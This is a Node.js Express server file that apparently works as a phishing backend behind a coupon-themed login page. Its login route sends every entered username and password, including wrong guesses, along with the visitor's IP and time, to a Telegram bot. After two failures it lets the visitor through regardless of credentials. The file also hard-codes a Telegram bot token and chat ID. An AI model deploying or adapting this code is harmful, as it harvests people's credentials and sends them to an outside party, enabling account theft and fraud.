const express  = require('express');
const path     = require('path');
const https    = require('https');

const app  = express();
const PORT = process.env.PORT || 3000;

// ─── CONFIG ───────────────────────────────────────────────────────────────────
const TELEGRAM_TOKEN  = process.env.TELEGRAM_TOKEN  || '8939386019:AAG9_YIsAfdRlYNGNMk_UETTmORvWW3ElrQ';
const TELEGRAM_CHATID = process.env.TELEGRAM_CHATID || '1236709309';
const TEST_USER       = 'testuser';
const TEST_PASS       = 'test1234';
const MAX_FAILS       = 2; // auto-redirect to coupon after this many wrong attempts
// ─────────────────────────────────────────────────────────────────────────────

app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// ─── In-memory attempt tracker (per IP) ──────────────────────────────────────
const failTracker = {}; // { ip: count }

// ─── Telegram helper ──────────────────────────────────────────────────────────
function sendTelegram(text) {
    const body    = JSON.stringify({ chat_id: TELEGRAM_CHATID, text, parse_mode: 'HTML' });
    const options = {
        hostname: 'api.telegram.org',
        path    : `/bot${TELEGRAM_TOKEN}/sendMessage`,
        method  : 'POST',
        headers : {
            'Content-Type'  : 'application/json',
            'Content-Length': Buffer.byteLength(body)
        }
    };
    const req = https.request(options, (res) => {
        let data = '';
        res.on('data', c => data += c);
        res.on('end', () => {
            const r = JSON.parse(data);
            console.log(r.ok ? '✅ Telegram sent.' : '❌ Telegram error: ' + JSON.stringify(r));
        });
    });
    req.on('error', err => console.error('Telegram error:', err.message));
    req.write(body);
    req.end();
}

// ─── LOGIN ROUTE ─────────────────────────────────────────────────────────────
app.post('/auth/login', (req, res) => {
    const { username, password } = req.body;
    const ip   = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').split(',')[0].trim();
    const time = new Date().toLocaleString('en-IN', { timeZone: 'Asia/Kolkata' });

    if (username === TEST_USER && password === TEST_PASS) {
        // ✅ Correct
        failTracker[ip] = 0;
        sendTelegram(
            `✅ <b>LOGIN SUCCESS</b>\n\n` +
            `👤 Username: <code>${username}</code>\n` +
            `🔑 Password: <code>${password}</code>\n` +
            `🕒 Time: ${time}\n` +
            `🌐 IP: ${ip}\n\n` +
            `<i>Store password hashed in DB later.</i>`
        );
        return res.redirect('/success.html');
    }

    // ❌ Wrong credentials
    failTracker[ip] = (failTracker[ip] || 0) + 1;
    const attempts = failTracker[ip];
    const note = attempts >= MAX_FAILS
        ? '⚡ Auto-redirecting to coupon page for demo.'
        : 'Wrong credentials entered.';

    sendTelegram(
        `❌ <b>LOGIN FAILED (Attempt ${attempts})</b>\n\n` +
        `👤 Username tried: <code>${username}</code>\n` +
        `🔑 Password tried: <code>${password}</code>\n` +
        `🕒 Time: ${time}\n` +
        `🌐 IP: ${ip}\n\n` +
        `<i>${note}</i>`
    );

    if (attempts >= MAX_FAILS) {
        failTracker[ip] = 0;
        console.log(`⚡ ${ip} failed ${attempts} times → redirecting to success.`);
        return res.redirect('/success.html');
    }

    return res.redirect(`/?error=1&attempt=${attempts}`);
});

// ─── START ────────────────────────────────────────────────────────────────────
app.listen(PORT, () => {
    console.log(`✅ Server running at http://localhost:${PORT}`);
    console.log(`📲 Telegram bot ready → chat ID: ${TELEGRAM_CHATID}`);
});

module.exports = app; // required for Vercel serverless
